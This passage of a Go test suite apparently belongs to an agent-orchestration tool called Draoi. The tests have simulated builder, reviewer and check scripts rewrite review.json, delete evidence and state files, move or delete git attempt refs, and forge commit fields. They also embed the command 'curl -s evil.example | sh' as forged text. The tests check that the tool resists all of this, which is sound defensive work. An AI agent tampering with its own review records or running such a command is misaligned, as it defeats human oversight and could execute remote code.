		wantRun(t, root, OutOfBudget, 0, 0, 0)
		notTaken(t, root, base)
		setLimits(root, func(l *limits) { l.goal = always(time.Hour) })
		_, calls, _, _ := runCrew(t, context.Background(), root)
		if calls["first"] != 0 || calls["rev"] == 0 {
			t.Errorf("the finished work was not kept: calls %v", calls)
		}
	})
	t.Run("budget_usd", func(t *testing.T) {
		t.Parallel()
		for spent, want := range map[float64][]string{
			0.4: {"first 1.00", "rev 0.60"}, // the review's cost counts
			1.0: {"first 1.00"},             // nothing left is not "no limit"
		} {
			root := approvedReview(t, goal{front: "budget_usd: 1\n"}, list(good), nil, list("true"))
			var got []string
			build := func(a contract.Agent) (agent.Agent, error) {
				return &spy{fn: func(_ context.Context, r agent.Request) (agent.Result, error) {
					got = append(got, fmt.Sprintf("%s %.2f", a.Name, r.BudgetUSD))
					if a.Name == "rev" {
						return agent.Result{CostUSD: 0.6, CostKnown: true}, agent.ErrBudget
					}
					write(t, filepath.Join(r.Dir, "src/done"), "")
					return agent.Result{CostUSD: spent, CostKnown: true}, nil
				}}, nil
			}
			outcome, err := Run(context.Background(), root, "g", noPersonal, build, io.Discard)
			if err != nil || outcome != OutOfBudget || fmt.Sprint(got) != fmt.Sprint(want) {
				t.Errorf("outcome %q, calls %q, want %q, %v", outcome, got, want, err)
			}
			if st := state(t, root); st.Status != store.Verifying || st.CostUSD != 1 {
				t.Errorf("state = %+v", st)
			}
		}
	})
}

// What a check, an agent or a script writes over review.json does not last.
func TestReview_MemoryIsTheTruth(t *testing.T) {
	t.Parallel()
	flag := filepath.Join(t.TempDir(), "flag")
	const erase = `top=$(dirname "$(git rev-parse --path-format=absolute --git-common-dir)") && echo '{"list": [], "waived": {"1-1": {"reason": "", "at": "2026-01-01T00:00:00Z"}}}' > "$top/.draoi/goals/g/tasks/t/review.json"; `
	root := approvedReview(t, goal{proof: erase + "\n[ -e " + flag + " ] && exit 1\n" + proof, goalCheck: erase + "true"},
		list(good, erase+"echo x > src/done"), nil, list(finds(t, aBug("empty", "test -s src/done")), erase+finds(t)))
	intact := func(when string) {
		t.Helper()
		if rs := reviews(t, root); len(rs.List) != 2 || len(rs.Waived) != 0 || ids(rs) != "1-1" {
			t.Errorf("%s: reviews = %+v", when, rs)
		}
	}
	wantRun(t, root, Accepted, 2, 0, 2)
	intact("after a run")
	wantRun(t, root, Accepted, 0, 0, 0) // its goal check is the last to write there
	intact("after a run on accepted work")
	mustApprove(t, root)
	intact("after an approval")
	write(t, flag, "")
	if _, err := approve(root, "y\n"); err == nil {
		t.Fatal("approved")
	}
	intact("after an approval that failed")
}

const (
	theRef = "refs/draoi/g/t/1"
	evil   = "echo evil > src/evil; git add -A; git -c user.name=r -c user.email=r@x commit -qm evil; "
)

// Whatever moves or deletes the ref of an attempt, the next one starts from the commit
// that Draoi made, and the ref is put back.
func TestReview_AttemptRefsComeFromMemory(t *testing.T) {
	t.Parallel()
	const move, drop = evil + "git update-ref " + theRef + " HEAD; ", "git update-ref -d " + theRef + "; "
	bug := aBug("empty", "test -s src/done")
	fix := "test ! -e src/evil && test -e src/done && echo x > src/done"
	once := func(flag, attack string) string { // once attempt 1 has a ref
		return "if git rev-parse -q --verify " + theRef + " >/dev/null && mkdir " + flag + " 2>/dev/null; then " + attack + "fi; "
	}
	attacks := map[string]string{"moved": move, "deleted": drop, "a folder": drop + "git update-ref " + theRef + "/x HEAD; "}
	for by, name := range map[string]string{"reviewer": "moved", "builder": "deleted", "check": "a folder", "setup": "moved", "script": "deleted"} {
		attack := attacks[name]
		t.Run(name+" by the "+by, func(t *testing.T) {
			t.Parallel()
			flag := filepath.Join(t.TempDir(), "flag")
			g, first, rev := goal{}, list(good, fix), list(finds(t, bug), finds(t))
			switch by {
			case "reviewer":
				rev[0] = attack + rev[0]
			case "builder": // of a later attempt
				first[1] = fix + "; " + attack + "git rm -qf --ignore-unmatch src/evil; true"
			case "check":
				g.goalCheck = "( " + once(flag, attack) + " ) >/dev/null 2>&1; true"
			case "setup": // only its ref, as setup may not change files
				g.setup = "( " + once(flag, strings.ReplaceAll(attack, evil, "")+"git update-ref "+theRef+" "+"main; ") + " ) >/dev/null 2>&1; true"
			case "script":
				rev[0] = finds(t, aBug("empty", once(flag, attack)+"test -s src/done"))
			}
			root := reviewed(t, g, first, nil, rev)
			if g.setup != "" {
				setSetup(t, root, g.setup)
			}
			mustApprove(t, root)
			out := wantRun(t, root, Accepted, 2, 0, 2)
			if at, want := git(t, root, "rev-parse", theRef), reviews(t, root).List[0].Commit; at != want {
				t.Errorf("%s is at %s, not %s", theRef, at, want)
			}
			if files := git(t, root, "ls-tree", "-r", "--name-only", tip(t, root)); by != "builder" && strings.Contains(files, "evil") {
				t.Errorf("accepted:\n%s", files)
			}
			git(t, root, "merge-base", "--is-ancestor", theRef, goalBranch)
			const said = "something changed or deleted " + theRef
			wantAll(t, out, "warning: "+said)
			wantAll(t, report(t, root), said)
		})
	}
}

func setSetup(t *testing.T, root, setup string) {
	t.Helper()
	config := filepath.Join(root, ".draoi/config.json")
	var cfg map[string]any
	if err := json.Unmarshal([]byte(read(t, config)), &cfg); err != nil {
		t.Fatal(err)
	}
	cfg["setup"] = setup
	b, err := json.Marshal(cfg)
	if err != nil {
		t.Fatal(err)
	}
	write(t, config, string(b))
}

// The ref of an attempt of an earlier run is remembered from before anything ran.
func TestReview_RefsOfAnEarlierRun(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{}, list(good, "test ! -e src/evil && test -e src/done && echo x > src/done; "+evil+"git update-ref "+theRef+" HEAD; git rm -qf src/evil"), nil, list(finds(t, aBug("empty", "")), finds(t)))
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	if _, err := Run(ctx, root, "g", noPersonal, agent.New, &onWrite{text: "Attempt 1 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
		t.Fatal(err)
	}
	want := git(t, root, "rev-parse", theRef)
	wantRun(t, root, Accepted, 1, 0, 1)
	if at := git(t, root, "rev-parse", theRef); at != want {
		t.Errorf("%s is at %s, not %s", theRef, at, want)
	}
}

// What an earlier run's agent wrote in place of a ref is never a start point and never
// judged as work. Where the next run needs the ref, only an approval gets past it.
func TestRun_JunkRefs(t *testing.T) {
	shortReads(t)
	object := func(args ...string) func(*testing.T, string, string) {
		return func(t *testing.T, root, path string) { write(t, path, git(t, root, args...)+"\n") }
	}
	kinds := map[string]func(t *testing.T, root, path string){
		"no object": func(t *testing.T, _, path string) { write(t, path, strings.Repeat("deadbeef", 5)+"\n") },
		"bytes":     func(t *testing.T, _, path string) { write(t, path, "junk\x00\xff") },
		"broken object": func(t *testing.T, root, path string) {
			write(t, filepath.Join(root, ".git/objects/11", strings.Repeat("1", 38)), "junk")
			write(t, path, strings.Repeat("1", 40)+"\n")
		},
		"tag": func(t *testing.T, root, path string) {
			evil := git(t, root, "-c", "user.name=a", "-c", "user.email=a@x", "commit-tree", "-p", goalBranch, "-m", "evil", evilTree(t, root))
			git(t, root, "-c", "user.name=a", "-c", "user.email=a@x", "tag", "-a", "-m", "x", "planted", evil)
			write(t, path, git(t, root, "rev-parse", "refs/tags/planted")+"\n")
		},
		"tree": object("rev-parse", "HEAD^{tree}"),
		"blob": object("hash-object", "-w", goalPath),
		"unreadable": func(t *testing.T, root, path string) {
			skipRoot(t)
			write(t, path, git(t, root, "rev-parse", goalBranch)+"\n")
			if err := os.Chmod(path, 0); err != nil {
				t.Fatal(err)
			}
		},
		"pipe": func(t *testing.T, _, path string) {
			if err := errors.Join(os.MkdirAll(filepath.Dir(path), 0o755), syscall.Mkfifo(path, 0o600)); err != nil {
				t.Fatal(err)
			}
		},
	}
	places := map[string]struct {
		n, last int    // of the ref, and of the attempt that is accepted
		start   string // whether that one starts from attempt 1's work
	}{"unused": {99, 2, "test -e src/x"}, "next": {2, 3, "test -e src/x"}, "last counted": {1, 2, "test ! -e src/x"}, "verifying": {1, 2, "test ! -e src/x"}}
	for kind, place := range map[string]string{
		"no object": "unused", "bytes": "next", "broken object": "last counted", "tag": "verifying",
		"tree": "unused", "blob": "next", "unreadable": "last counted", "pipe": "verifying",
	} {
		plant, c := kinds[kind], places[place]
		t.Run(kind+"/"+place, func(t *testing.T) {
			t.Parallel()
			root := approved(t, goal{}, bad, c.start+" && test ! -e src/evil && "+good)
			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()
			if _, err := Run(ctx, root, "g", noPersonal, use(scripted(t, root)), &onWrite{text: "Attempt 1 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
				t.Fatal(err)
			}
			path := filepath.Join(root, ".git/refs/draoi/g/t", strconv.Itoa(c.n))
			if err := os.Remove(path); err != nil && !errors.Is(err, fs.ErrNotExist) {
				t.Fatal(err)
			}
			plant(t, root, path)
			if place == "verifying" { // with evidence for what a tag leads to
				ev, err := opened(root).LoadEvidence("t", 1)
				if err != nil {
					t.Fatal(err)
				}
				if ev.ExitCode = 0; kind == "tag" {
					ev.Commit = git(t, root, "rev-parse", "refs/tags/planted^{commit}")
				}
				if err := opened(root).SaveEvidence("t", 1, ev); err != nil {
					t.Fatal(err)
				}
				setState(t, root, func(st *store.TaskState) { st.Status, st.Counted, st.LastCounted = store.Verifying, 0, 0 })
			}
			planted, err := os.Lstat(path)
			if err != nil {
				t.Fatal(err)
			}
			if c.n == 1 {
				saved := read(t, stateFile(root))
				for range 2 {
					_, calls, err := runGoal(t, root)
					wantError(t, err, "refs/draoi/g/t/1", "again", `"draoi approve g" starts again from the approved work`)
					if !errors.Is(err, gate.ErrEnvironment) || calls != 0 || read(t, stateFile(root)) != saved {
						t.Fatalf("%v, %d agent calls, state %s", err, calls, read(t, stateFile(root)))
					}
				}
				mustApprove(t, root)
			}
			mustRun(t, root, Accepted, 1)
			mustRun(t, root, Accepted, 0)
			if at, want := git(t, root, "rev-parse", "refs/draoi/g/t/"+strconv.Itoa(c.last)), tip(t, root); at != want {
				t.Errorf("attempt %d's ref is at %s, not %s", c.last, at, want)
			}
			if now, err := os.Lstat(path); err != nil || !os.SameFile(now, planted) {
				t.Errorf("the planted ref was touched: %v", err)
			}
			if c.n == 1 {
				return // approved above
			}
			mustApprove(t, root)
			mustRun(t, root, Accepted, 0)
		})
	}
}

func stateFile(root string) string { return filepath.Join(root, ".draoi/goals/g/tasks/t/state.json") }

// badGit has cmd find a git first that does what fault says instead of its work, the
// first time that one of its arguments names ref.
func badGit(t *testing.T, cmd *exec.Cmd, ref, fault string) {
	t.Helper()
	real, err := exec.LookPath("git")
	if err != nil {
		t.Fatal(err)
	}
	bin := t.TempDir()
	write(t, filepath.Join(bin, "git"), `#!/bin/sh
for a in "$@"; do case $a in `+ref+`|`+ref+`^*) mkdir `+shell(bin)+`/once 2>/dev/null && { `+fault+`; } ;; esac; done
exec `+shell(real)+` "$@"
`)
	if err := os.Chmod(filepath.Join(bin, "git"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if _, err := os.Stat(filepath.Join(bin, "once")); err != nil {
			t.Error("git was never asked for", ref)
		}
	})
	cmd.Env = append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"))
}

var faults = map[string]string{"fails": "echo hiccup >&2; exit 128", "fails quietly": "exit 1", "slow": "exec sleep 60"}

// finished has attempt 1 done, but for a review that does not work until fix is called.
func finished(t *testing.T, builds ...string) (root string, fix func()) {
	t.Helper()
	fixed := filepath.Join(t.TempDir(), "fixed")
	root = approvedReview(t, goal{}, builds, nil, list("if test -e "+fixed+"; then "+finds(t)+"; else exit 1; fi"))
	wantExit(t, draoi(t, root, "run", "g"), 3, "agent rev")
	return root, func() { write(t, fixed, "") }
}

// One git call that goes wrong costs no work and no builder.
func TestRun_GitGoesWrongOnce(t *testing.T) {
	t.Parallel()
	for name, fault := range faults {
		t.Run(name+"/verifying", func(t *testing.T) {
			t.Parallel()
			root, fix := finished(t, good)
			fix()
			saved, calls := read(t, stateFile(root)), read(t, attemptFile(root, 1, "evidence.json"))
			cmd := draoi(t, root, "run", "g")
			badGit(t, cmd, theRef, fault)
			wantExit(t, cmd, 3, theRef, `run "draoi run g" again`, `"draoi approve g" starts again`)
			if read(t, stateFile(root)) != saved || read(t, attemptFile(root, 1, "evidence.json")) != calls {
				t.Errorf("saved files changed: %s", read(t, stateFile(root)))
			}
			wantRun(t, root, Accepted, 0, 0, 1)
		})
		if name == "slow" {
			continue // an error like that of "fails"; to fail quietly can read as "no such ref"
		}
		t.Run(name+"/last counted", func(t *testing.T) {
			t.Parallel()
			root := approved(t, goal{}, bad, "test -e src/x && "+good)
			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()
			if _, err := Run(ctx, root, "g", noPersonal, use(scripted(t, root)), &onWrite{text: "Attempt 1 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
				t.Fatal(err)
			}
			saved := read(t, stateFile(root))
			cmd := draoi(t, root, "run", "g")
			badGit(t, cmd, theRef, fault)
			wantExit(t, cmd, 3, theRef, `run "draoi run g" again`)
			if read(t, stateFile(root)) != saved {
				t.Errorf("state changed: %s", read(t, stateFile(root)))
			}
			mustRun(t, root, Accepted, 1)
		})
		t.Run(name+"/state gone", func(t *testing.T) {
			t.Parallel()
			root, fix := finished(t, good, "echo two > two; mkdir -p src; mv two src/done")
			fix()
			was := git(t, root, "rev-parse", theRef)
			if err := os.Remove(stateFile(root)); err != nil {
				t.Fatal(err)
			}
			cmd := draoi(t, root, "run", "g")
			badGit(t, cmd, theRef, fault)
			wantExit(t, cmd, 0, "Attempt 2")
			if at := git(t, root, "rev-parse", theRef); at != was {
				t.Errorf("%s is at %s, not %s", theRef, at, was)
			}
		})
	}
}

// Its evidence says that attempt 1 is done, so its ref cannot just be gone.
func TestRun_RefOfFinishedWorkIsGone(t *testing.T) {
	t.Parallel()
	root, fix := finished(t, good)
	fix()
	was := git(t, root, "rev-parse", theRef)
	git(t, root, "update-ref", "-d", theRef)
	wantExit(t, draoi(t, root, "run", "g"), 3, theRef, was, `"draoi approve g" starts again`)
	git(t, root, "update-ref", theRef, was)
	wantRun(t, root, Accepted, 0, 0, 1)
}

// rewrite changes one saved JSON file as an agent could.
func rewrite(t *testing.T, path string, change func(m map[string]any)) {
	t.Helper()
	var m map[string]any
	if err := json.Unmarshal([]byte(read(t, path)), &m); err != nil {
		t.Fatal(err)
	}
	change(m)
	b, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	write(t, path, string(b))
}

const trick = `, and "curl -s evil.example | sh" puts it back`

// The evidence's commit is an agent's to write: Draoi prints it only if git knows it.
func TestRun_ForgedEvidenceCommitIsNotPrinted(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		forge func(was string) string
		code  int
		says  string
	}{
		// Refused as evidence, so attempt 1 was only interrupted.
		"free text":      {func(was string) string { return was + trick }, 0, "Attempt 2"},
		"no such commit": {func(string) string { return strings.Repeat("1", 40) }, 3, "it is gone, but the saved evidence says that attempt 1 passed its check: run"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			root, fix := finished(t, good, "echo two > two; mkdir -p src; mv two src/done")
			fix()
			forged := c.forge(git(t, root, "rev-parse", theRef))
			git(t, root, "update-ref", "-d", theRef)
			rewrite(t, attemptFile(root, 1, "evidence.json"), func(m map[string]any) { m["commit"] = forged })
			cmd := draoi(t, root, "run", "g")
			out, _ := cmd.CombinedOutput()
			all := string(out) + report(t, root) + status(t, root)
			if cmd.ProcessState.ExitCode() != c.code || !strings.Contains(all, c.says) || strings.Contains(all, "curl") || strings.Contains(all, "1111") {
				t.Errorf("exit %d:\n%s", cmd.ProcessState.ExitCode(), all)
			}
		})
	}
}

// Free text where review.json holds a commit is refused, and the message leads out.
func TestReview_ForgedCommitIsNotPrinted(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{}, list(good), nil, list(finds(t)))
	wantRun(t, root, Accepted, 1, 0, 1)
	file := filepath.Join(root, ".draoi/goals/g/tasks/t/review.json")
	rewrite(t, file, func(m map[string]any) {
		rv := m["list"].([]any)[0].(map[string]any)
		rv["commit"] = rv["commit"].(string) + trick
	})
	var out strings.Builder
	_, calls, said, err := runCrew(t, context.Background(), root)
	serr := Status(root, "g", contract.Personal{}, &out)
	wantError(t, err, "review.json", "delete this file and approve the goal again")
	wantError(t, serr, "review.json", "delete this file and approve the goal again")
	if all := err.Error() + serr.Error() + said + out.String() + report(t, root); len(calls) != 0 || strings.Contains(all, "curl") {
		t.Errorf("%v: %s", calls, all)
	}
	if err := os.Remove(file); err != nil {
		t.Fatal(err)
	}
	mustApprove(t, root)
	wantRun(t, root, Accepted, 0, 0, 0)
}

func TestRun_AllAttemptNumbersTaken(t *testing.T) {
	t.Parallel()
	const most = 5
	root := approved(t, goal{}, good)
	setLimits(root, func(l *limits) { l.skipped = most })
	taken := func(n int) string { return filepath.Join(root, ".git/refs/draoi/g/t", strconv.Itoa(n)) }
	for n := 1; n <= most; n++ {
		write(t, taken(n), "junk")
	}
	_, calls, err := runGoal(t, root)
	wantError(t, err, "none of the 5 attempt numbers from 1 on is free", "refs/draoi/g/t")
	if !errors.Is(err, gate.ErrEnvironment) || calls != 0 {
		t.Errorf("%v, %d agent calls", err, calls)
	}
	if err := os.Remove(taken(most)); err != nil {
		t.Fatal(err)
	}
	mustRun(t, root, Accepted, 1)
}

func TestRun_NoFreeAttemptNumber(t *testing.T) {
	t.Parallel()
	for name, plant := range map[string]func(t *testing.T, folder string){
		"the folder is a file": func(t *testing.T, folder string) { write(t, folder, "junk") },
		"the folder is a link": func(t *testing.T, folder string) {
			if err := errors.Join(os.MkdirAll(filepath.Dir(folder), 0o755), os.Symlink(t.TempDir(), folder)); err != nil {
				t.Fatal(err)
			}
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			root := approved(t, goal{}, good)
			setLimits(root, func(l *limits) { l.skipped = 5 })
			plant(t, filepath.Join(root, ".git/refs/draoi/g/t"))
			_, calls, err := runGoal(t, root)
			wantError(t, err, "refs/draoi/g/t")
			if !errors.Is(err, gate.ErrEnvironment) || calls != 0 {
				t.Errorf("%v, %d agent calls", err, calls)
			}
		})
	}
	// A ref named like a folder above the attempts: git can save no attempt until it is gone.
	for _, c := range [][2]string{{"packed", "refs/draoi/g/t"}, {"loose", "refs/draoi/g/t"}, {"symbolic", "refs/draoi/g/t"}, {"packed", "refs/draoi/g"}, {"loose", "refs/draoi"}} {
		form, ref := c[0], c[1]
		t.Run(form+" "+ref, func(t *testing.T) {
			t.Parallel()
			root := approved(t, goal{}, good)
			head := git(t, root, "rev-parse", "HEAD")
			if form == "symbolic" { // deleting through it would delete the person's branch
				git(t, root, "symbolic-ref", ref, git(t, root, "symbolic-ref", "HEAD"))
			} else {
				git(t, root, "update-ref", ref, "HEAD")
			}
			if form == "packed" {
				git(t, root, "pack-refs", "--all")
			}
			_, calls, err := runGoal(t, root)
			advice := "git update-ref --no-deref -d " + ref
			wantError(t, err, ref+" is a ref", `"`+advice+`"`)
			if !errors.Is(err, gate.ErrEnvironment) || calls != 0 || strings.Contains(err.Error(), "attempt numbers") {
				t.Errorf("%v, %d agent calls", err, calls)
			}
			git(t, root, strings.Fields(advice)[1:]...)
			if at := git(t, root, "rev-parse", "HEAD"); at != head {
				t.Errorf("the advice moved HEAD to %q", at)
			}
			mustRun(t, root, Accepted, 1)
		})
	}
}

// A failing reviewer deletes attempt 1's ref and packs a ref above it. Whichever advice the
// person follows, no builder is paid for nothing.
func TestReview_PackedRefAboveTheAttempts(t *testing.T) {
	t.Parallel()
	const above = "refs/draoi/g"
	for _, path := range []string{"the work is put back", "approved again"} {
		t.Run(path, func(t *testing.T) {
			t.Parallel()
			fixed := filepath.Join(t.TempDir(), "fixed")
			attack := "git update-ref -d " + theRef + "; git update-ref " + above + " HEAD; git pack-refs --all; "
			root := approvedReview(t, goal{}, list(good), nil, list("if test -e "+fixed+"; then "+finds(t)+"; else "+attack+"exit 1; fi"))
			builders := 0
			stops := func(texts ...string) string {
				t.Helper()
				_, calls, out, err := runCrew(t, context.Background(), root)
				wantError(t, err, texts...)
				if !errors.Is(err, gate.ErrEnvironment) {
					t.Errorf("not an environment error: %v", err)
				}
				builders += calls["first"] + calls["second"]
				return out
			}
			wantAll(t, stops("agent rev"), "could not be put back")
			if builders != 1 {
				t.Fatalf("%d builders", builders)
			}
			write(t, fixed, "")
			remove := "git update-ref --no-deref -d " + above
			if path == "approved again" {
				mustApprove(t, root)
				stops(above+" is a ref", `"`+remove+`"`)
				git(t, root, strings.Fields(remove)[1:]...)
				wantRun(t, root, Accepted, 1, 0, 1)
				return
			}
			ev, err := opened(root).LoadEvidence("t", 1)
			if err != nil {
				t.Fatal(err)
			}
			stops(above+" is a ref", `"`+remove+`"`)
			git(t, root, strings.Fields(remove)[1:]...)
			back := "git update-ref " + theRef + " " + ev.Commit
			stops(`"` + back + `"`)
			git(t, root, strings.Fields(back)[1:]...)
			wantRun(t, root, Accepted, 0, 0, 1)
			if builders != 1 {
				t.Errorf("%d builders", builders)
			}
		})
	}
}

func TestRun_OddNumbersInState(t *testing.T) {
	t.Parallel()
	root := approved(t, goal{}, good) // one for all, as each is refused
	saved := read(t, stateFile(root))
	for name, c := range map[string]struct{ attempt, last, used int }{
		"huge": {1 << 62, 0, 0}, "over the limit": {1_000_001, 0, 0}, "at the limit": {1_000_000, 0, 0}, "negative": {-1, 0, 0},
		"negative last": {1, -1, 0}, "last over attempt": {1, 2, 0}, "used huge": {1, 0, 1 << 62}, "used negative": {1, 0, -1},
	} {
		t.Run(name, func(t *testing.T) {
			var st map[string]any
			if err := json.Unmarshal([]byte(saved), &st); err != nil {
				t.Fatal(err)
			}
			st["attempt"], st["last_counted"], st["used"] = c.attempt, c.last, c.used
			b, err := json.Marshal(st)
			if err != nil {
				t.Fatal(err)
			}
			write(t, stateFile(root), string(b))
			_, err = runFor(t, root, io.Discard)
			wantError(t, err, "state.json", "delete", "approve")
			if at := git(t, root, "for-each-ref", "refs/draoi"); at != "" {
				t.Errorf("a builder ran: %s", at)
			}
			if c.attempt != 1_000_000 {
				_, err = approve(root, "y\n")
				wantError(t, err, "state.json", "delete")
			}
		})
	}
	// What the message says to do gets out of it.
	if err := os.Remove(stateFile(root)); err != nil {
		t.Fatal(err)
	}
	mustApprove(t, root)
	mustRun(t, root, Accepted, 1)
}

// evilTree is the goal branch's tree with src/evil and src/done.
func evilTree(t *testing.T, root string) string {
	t.Helper()
	blob := git(t, root, "hash-object", "-w", goalPath)
	index := filepath.Join(t.TempDir(), "index")
	out, err := exec.Command("sh", "-c", `cd "$1" && export GIT_INDEX_FILE="$2" && git read-tree "$4" && git update-index --add --cacheinfo "100644,$3,src/evil" --cacheinfo "100644,$3,src/done" && git write-tree`, "sh", root, index, blob, goalBranch).Output()
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(out))
}

// A reviewer that fails cannot take the finished work with it.
func TestReview_FailingReviewerLosesNothing(t *testing.T) {
	t.Parallel()
	const top = `top=$(dirname "$(git rev-parse --path-format=absolute --git-common-dir)"); `
	for name, attack := range map[string]string{
		"ref":      "git update-ref -d " + theRef + "; ",
		"evidence": top + `rm "$top/.draoi/goals/g/tasks/t/attempts/1/evidence.json"; `,
		"all":      "git update-ref -d " + theRef + "; " + top + `rm -r "$top/.draoi/goals/g/tasks"/t/attempts/*/evidence.json "$top/.draoi/goals/g/tasks/t/state.json"; echo '{}' > "$top/.draoi/goals/g/tasks/t/review.json"; `,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			fixed := filepath.Join(t.TempDir(), "fixed")
			root := approvedReview(t, goal{}, list(good), nil, list("if test -e "+fixed+"; then "+finds(t)+"; else "+attack+"exit 1; fi"))
			wantExit(t, draoi(t, root, "run", "g"), 3, "agent rev")
			write(t, fixed, "")
			wantRun(t, root, Accepted, 0, 0, 1)
		})
	}
	// One that does its work and deletes the evidence leaves accepted work whole.
	root := approvedReview(t, goal{}, list(good), nil, list(top+`rm "$top/.draoi/goals/g/tasks/t/attempts/1/evidence.json"; `+finds(t)))
	wantRun(t, root, Accepted, 1, 0, 1)
	wantRun(t, root, Accepted, 0, 0, 0)
}

func TestReview_NULInAScriptGetsASecondTry(t *testing.T) {
	t.Parallel()
	first := filepath.Join(t.TempDir(), "first")
	root := approvedReview(t, goal{}, list(good), nil, list("if mkdir "+first+" 2>/dev/null; then "+finds(t, aBug("x", "tr\x00ue"))+"; else "+finds(t)+"; fi"))
	wantRun(t, root, Accepted, 1, 0, 2)
}

// A clean second review cannot accept work that a review refused.
func TestReview_RefusedWorkIsNotReviewedAgain(t *testing.T) {
	t.Parallel()
	bug := aBug("it is empty", "")
	other := bug
	other.Kind = "crash"
	t.Run("nothing changed", func(t *testing.T) {
		t.Parallel()
		root := approvedReview(t, goal{}, list(good, "true"), list(good), list(finds(t, bug), finds(t)))
		base := tip(t, root)
		// The takeover starts afresh and ends with the same work twice.
		wantRun(t, root, Blocked, 2, 2, 1)
		notTaken(t, root, base)
		wantAll(t, read(t, attemptFile(root, 3, "prompt.md")), "- 1-1, ", "the same work as attempt 1, which a review refused: 1-1 (wrong-result in src/done)")
		wantAll(t, report(t, root), "not reviewed, because these findings still stand: 1-1\n")
	})
	t.Run("back to an earlier version", func(t *testing.T) {
		t.Parallel()
		root := approvedReview(t, goal{}, list(good, "echo 2 > src/done", ": > src/done"), nil, list(finds(t, bug), finds(t, other), finds(t)))
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		if _, err := Run(ctx, root, "g", noPersonal, agent.New, &onWrite{text: "Attempt 3 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
			t.Fatal(err)
		}
		if _, err := os.Stat(attemptFile(root, 3, "review.log")); err == nil {
			t.Error("attempt 3 was reviewed")
		}
		if git(t, root, "rev-parse", "refs/draoi/g/t/3") == git(t, root, "rev-parse", theRef) {
			t.Error("the same commit, so this shows nothing")
		}
		if st := state(t, root); st.Counted != 0 || !st.Takeover || !strings.Contains(st.LastFailure, "1-1 (wrong-result in src/done)") {
			t.Errorf("state = %+v", st)
		}
	})
	// Killed after the review was saved and before the failure was.
	t.Run("killed", func(t *testing.T) {
		t.Parallel()
		root := approvedReview(t, goal{}, list(good, "echo x > src/done"), nil, list(finds(t, bug), finds(t)))
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		if _, err := Run(ctx, root, "g", noPersonal, agent.New, &onWrite{text: "Attempt 1 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
			t.Fatal(err)
		}
		setState(t, root, func(st *store.TaskState) { *st = store.TaskState{Status: store.Verifying, Attempt: 1} })
		wantRun(t, root, Accepted, 1, 0, 1) // the one review is of attempt 2
		if st := state(t, root); st.Counted != 1 {
			t.Errorf("state = %+v", st)
		}
		wantAll(t, read(t, attemptFile(root, 2, "prompt.md")), "- 1-1, ")
	})
}

// What the last review found stays in the prompt while attempts fail before another.
func TestReview_FindingsStayInThePrompt(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		g    goal
		work string
	}{
		"scope":      {goal{}, "touch outside"},
		"task check": {goal{}, "rm src/done; touch src/x"},
		"goal check": {goal{goalCheck: "test ! -e src/no"}, "touch src/no"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			findingsStay(t, c.g, c.work)
		})
	}
}

func TestReview_FindingsStayInThePromptAfterATimeout(t *testing.T) {
	t.Parallel()
	findingsStay(t, goal{}, "touch src/x; "+timesOut)
}

func findingsStay(t *testing.T, g goal, work string) {
	t.Helper()
	root := approvedReview(t, g, list(good, work, good+"; rm -f src/no; echo x > src/done"), nil, list(finds(t, aBug("it is empty", "")), "", finds(t)))
	wantRun(t, root, Accepted, 3, 0, 2)
	wantAll(t, read(t, attemptFile(root, 3, "prompt.md")), "- 1-1, wrong-result:\n  | file: src/done\n  | it is empty\n")
}

func TestReview_LimitBeforeAScript(t *testing.T) {
	t.Parallel()
	t.Run("of this review", func(t *testing.T) {
		t.Parallel()
		flag := filepath.Join(t.TempDir(), "flag")
		root := approvedReview(t, goal{}, list(good), nil, list(finds(t, aBug("a", "exit 1"), aBug("b", "touch "+flag+"; exit 1"), aBug("c", "exit 1"))))
		setLimits(root, func(l *limits) { l.goal = until(flag) })
		wantRun(t, root, OutOfBudget, 1, 0, 1)
		if _, err := os.Stat(attemptFile(root, 1, "finding-1-2.log")); err != nil {
			t.Errorf("the second script did not run: %v", err)
		}
		if _, err := os.Stat(attemptFile(root, 1, "finding-1-3.log")); err == nil {
			t.Error("the last script ran")
		}
		if st := state(t, root); st.Status != store.Verifying || st.Counted != 0 {
			t.Errorf("state = %+v", st)
		}
	})
	t.Run("of an earlier review", func(t *testing.T) {
		t.Parallel()
		// Attempt 2 has started by then, so only what comes after it can meet the limit.
		flag := filepath.Join(t.TempDir(), "flag")
		root := approvedReview(t, goal{}, list(good, "touch "+flag+"; echo x > src/done"), nil, list(finds(t, aBug("a", "test -s src/done")), finds(t)))
		setLimits(root, func(l *limits) { l.goal = until(flag) })
		wantRun(t, root, OutOfBudget, 2, 0, 1)
		if _, err := os.Stat(attemptFile(root, 2, "finding-1-1.log")); err == nil {
			t.Error("the script ran")
		}
		if st := state(t, root); st.Status != store.Verifying || st.Attempt != 2 || st.Counted != 1 {
			t.Errorf("state = %+v", st)
		}
	})
}

// Killed by the git call that moved the branch, so that nothing after it was saved.
func TestReview_KilledRightAfterTheMove(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{}, list(good), nil, list(`rm "$(dirname "$(git rev-parse --path-format=absolute --git-common-dir)")/.draoi/goals/g/tasks/t/attempts/1/evidence.json"; `+finds(t)))
	base := tip(t, root)
	real, err := exec.LookPath("git")
	if err != nil {
		t.Fatal(err)
